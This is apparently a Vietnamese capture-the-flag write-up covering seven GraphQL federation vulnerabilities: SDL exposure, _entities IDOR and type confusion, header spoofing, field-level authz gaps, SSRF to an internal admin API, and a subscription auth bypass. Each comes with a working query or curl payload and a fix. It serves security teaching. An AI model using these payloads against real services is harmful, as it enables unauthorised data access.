# L3 - Writeups

## 1. Federation SDL leak

Nguyên nhân: gateway expose `_service { sdl }` của federation, kể cả khi introspection đã bị chặn.

```graphql
{ _service { sdl } }
# Trong SDL có comment: FLAG{federation_sdl_exposed}
```

Cách sửa: tắt meta field của federation ở môi trường public, hoặc yêu cầu auth nội bộ; không để flag/secret trong SDL.

## 2. Entity IDOR qua `_entities`

Nguyên nhân: resolver `_entities` gọi thẳng subgraph theo `id`, bỏ qua authorization của object.

```graphql
query($reps: [_Any!]!) {
  _entities(representations: $reps) { ... on Invoice { id amount memo } }
}
# variables: { "reps": [ { "__typename": "Invoice", "id": 2 } ] }
# FLAG{federation_entity_idor}
```

Cách sửa: mỗi entity resolver phải check quyền của viewer với object, giống query thường.

## 3. Type confusion qua `_Entity`

Nguyên nhân: union `_Entity` chứa type nội bộ `AdminUser`, và resolver trả dữ liệu nội bộ cho bất kỳ ai biết representation.

```graphql
query($reps: [_Any!]!) {
  _entities(representations: $reps) { ... on AdminUser { id username internalFlag } }
}
# variables: { "reps": [ { "__typename": "AdminUser", "id": 1 } ] }
# FLAG{federation_entity_type_confusion}
```

Cách sửa: không đưa type nội bộ vào entity union public; deny mặc định trong resolver.

## 4. Header trust giữa gateway và subgraph

Nguyên nhân: gateway forward header `X-User-Role` do client gửi; identity subgraph tin header đó thay vì tự xác thực.

```bash
curl -H 'Authorization: Bearer <bob-token>' -H 'X-User-Role: admin' ...
# { adminFlag } -> FLAG{gateway_header_trust}
```

Cách sửa: strip header do client gửi, dùng service-to-service signed context, subgraph không tin role từ header.

## 5. Field-level authorization ở subgraph

Nguyên nhân: `User.adminNotes` được gateway resolve bằng cách gọi admin subgraph với id của target user, không gửi viewer hay check quyền.

```graphql
{ user(id: 1) { username adminNotes } }
# FLAG{subgraph_field_authz}
```

Cách sửa: truyền viewer context và kiểm tra field-level authorization tại subgraph.

## 6. SSRF tới admin API

Nguyên nhân: `fetchUrl` fetch URL tùy ý, admin API tin tưởng network nội bộ nên endpoint `/internal/flag` không cần auth.

```graphql
{ fetchUrl(url: "http://admin-api:9001/internal/flag") }
# FLAG{ssrf_to_internal_admin}
```

Cách sửa: allowlist đích fetch, chặn network nội bộ; service nội bộ vẫn phải xác thực, không dựa vào network segmentation.

## 7. Subscription auth bypass

Nguyên nhân: `Subscription.adminEvents` không kiểm tra context trong `subscribe`.

```bash
curl -N -H 'accept: text/event-stream' \
  'http://localhost:4003/graphql?query=subscription%20%7B%20adminEvents%20%7B%20message%20flag%20%7D%20%7D'
# FLAG{subscription_auth_bypass}
```

Cách sửa: kiểm tra auth/role trong `subscribe`, giống mọi resolver khác.
